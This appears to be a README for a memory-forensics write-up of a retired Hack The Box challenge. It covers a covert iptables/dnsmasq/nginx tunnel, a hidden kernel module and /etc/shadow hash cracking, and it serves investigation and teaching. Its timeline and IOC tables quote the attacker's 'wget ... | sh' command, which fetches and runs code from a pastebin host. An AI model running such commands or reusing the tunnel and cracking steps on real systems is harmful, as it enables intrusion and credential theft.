# TunnelWithoutWalls — DFIR Investigation (HTB, Retired)

**Repository:** `tunnel-without-walls-dfir`
**Description:** DFIR writeup and memory-forensics artifacts from the Hack The Box "Tunnel Without Walls" challenge (retired). Volatility 3 analysis of a Lime memory dump: covert NAT/proxy tunnel, hidden unsigned kernel module (`Nullincrevenge`), and credential theft via `/etc/shadow`.

**Tools:** Volatility 3 · Lime · John the Ripper · Python · Git LFS

---

Memory-forensics investigation of a compromised Linux host. A Lime-format
physical memory dump (`memdump.mem`, ~4 GB) was acquired from the live system
and analyzed with **Volatility 3** (framework 2.28.2).

## Case summary

A low-privilege user (`jm`) established a covert outbound tunnel — the
"tunnel without walls" — using only legitimate tools, then hid a kernel-level
component from view:

- **NAT/forwarding tunnel**: `iptables` MASQUERADE rule for
  `192.168.211.0/24` out `ens192`, plus `FORWARD` ACCEPT rules between
  `ens224` and `ens192` — classic SOHO-style routing/NAT pivot.
- **DNS + proxy**: `dnsmasq` installed and reconfigured, and an `nginx:alpine`
  container (`jm_proxy`, `--network host`) serving a custom
  `default.conf` — a living-off-the-land proxy tunnel with no dedicated
  malware binary.
- **Hidden kernel module**: Volatility `hidden_modules` flags an
  unsigned, out-of-tree module named **`Nullincrevenge`** at
  `0xffffc0aa0040` (code size `0x4000`), tainted
  `OOT_MODULE,UNSIGNED_MODULE`. A partial copy was carved from memory
  (`Nullincrevenge_partial.ko`) for offline analysis.
- **Credential access**: `/etc/shadow` page recovered from memory and
  cracked with `md5crypt.py` + `rockyou.txt` via John the Ripper
  (`john.7z`, `7zr.exe`).

## Evidence timeline (from `bash.txt`, Volatility `linux.bash`)

| Time (UTC) | Activity |
|---|---|
| 08:17:25 | `docker run -v /etc/:/mnt -it alpine` — container used to read host `/etc` |
| 08:18:11 | `su jm` — privilege escalation to `jm` |
| 08:18:40 | `wget -q -O- https://pastebin.com/raw/hPEBtinX \| sh` — payload fetch/execution |
| 08:19–08:22 | `sysctl` IP forwarding, `iptables` NAT rules, `dnsmasq`, `nginx` proxy container |
| 08:26:26 | `insmod /lime-5.10.0-35-amd64.ko "path=/tmp/memdump.mem format=lime"` — attacker acquired the memory dump themselves |

## Indicators of Compromise (IOCs)

| Type | Value | Context |
|---|---|---|
| Kernel module | `Nullincrevenge` @ `0xffffc0aa0040` | Unsigned, out-of-tree, hidden from `lsmod` |
| File | `/tmp/memdump.mem`, `/lime-5.10.0-35-amd64.ko` | Memory acquisition artifacts |
| URL | `https://pastebin.com/raw/hPEBtinX` | Payload fetched via `wget \| sh` |
| User | `jm` | Compromised/created account used for tunnel |
| Network | `192.168.211.0/24` via `ens224`→`ens192` NAT | Internal segment being routed out |
| Process | `nginx:alpine` container `jm_proxy` (`--network host`) | Living-off-the-land proxy |
| Service | `dnsmasq` reconfigured + restarted | DNS redirect for tunnel |

## MITRE ATT&CK mapping

| Technique | Evidence |
|---|---|
| T1059.004 — Unix Shell | `bash` history recovery via Volatility |
| T1105 — Ingress Tool Transfer | `wget -q -O- https://pastebin.com/raw/hPEBtinX \| sh` |
| T1021 — Remote Services / T1572 | `su jm`, docker alpine container mounting `/etc` |
| T1090/T1572 — Proxy / Encrypted Channel | `iptables` MASQUERADE + `nginx` host-network proxy + `dnsmasq` |
| T1014 — Rootkit | Hidden unsigned module `Nullincrevenge` (`OOT_MODULE,UNSIGNED_MODULE`) |
| T1003.008 — OS Credential Dumping | `/etc/shadow` page recovered from memory, md5crypt hashes cracked |
| T1070 — Indicator Removal | Module hidden from module lists; `rm` of config/history files |

## Repository layout

### Scripts

- `lime.py` — minimal Lime memory-format segment parser/reader used to walk
  the dump outside Volatility.
- `md5crypt.py` — pure-Python `md5crypt` (`$1$`) implementation used to
  verify/crack recovered shadow hashes.

### Evidence (Volatility 3 output)

- `bash.txt` — recovered shell command history (timeline above)
- `hidden_modules.txt` — `linux.hidden_modules` scan result
- `ko_pages.txt` — page table walk of the hidden module's memory
- `psscan.txt` / `psaux.txt` — process listing / `ps` output
- `pagecache.txt` — page cache recovery output
- `ip_*.txt` — targeted page scans for `ash_history`, `dnsmasq.conf`,
  `dnsmasq.leases`, `root` history, `shadow`, `sysctl.conf`
- `Nullincrevenge_partial.ko` — carved hidden kernel module (partial)

### Large artifacts

- `rockyou.txt` — wordlist for hash cracking (~140 MB, Git LFS)
- `john.7z` — John the Ripper jumbo archive (password `x` inside; extract
  with `7zr.exe`, Git LFS)
- `memdump.mem` — Lime memory dump (~4.3 GB). **Not committed**: exceeds
  GitHub LFS's 2 GiB per-file limit. Kept locally; all derived Volatility
  output is in this repo.

### Tools

- `7zr.exe` — 7-Zip console extractor
- `john/` — extracted John the Ripper (not committed; re-extract from `john.7z`)

## Reproduce

```bash
# memory acquisition (on the target, as root)
insmod /lime-5.10.0-35-amd64.ko "path=/tmp/memdump.mem format=lime"

# analysis
vol -f memdump.mem linux.bash.Bash
vol -f memdump.mem linux.hidden_modules.Hidden_modules
vol -f memdump.mem linux.psscan.PsScan
python lime.py            # list Lime segments
python md5crypt.py        # sanity-check md5crypt implementation
```

## Key takeaways

- The "tunnel" needed **no malware binary** — iptables NAT, dnsmasq, and a
  stock `nginx:alpine` container were enough. Detection requires hunting for
  configuration drift (`sysctl`, `iptables -t nat`, container run args), not
  just file-based IOCs.
- The attacker tried to hide a kernel module, but Volatility's
  `hidden_modules` scan still surfaced it — memory forensics beats
  rootkit-level hiding on a live system.
- The memory dump itself was acquired by the attacker (`insmod lime.ko`),
  meaning volatile evidence was deliberately preserved — or the dump is
  part of the challenge hand-off.

## Notes

- `rockyou.txt` and `john.7z` are tracked via **Git LFS** — a normal
  `git clone` requires `git lfs` installed.
- `.venv/`, `__pycache__/`, and the extracted `john/` directory are
  git-ignored.
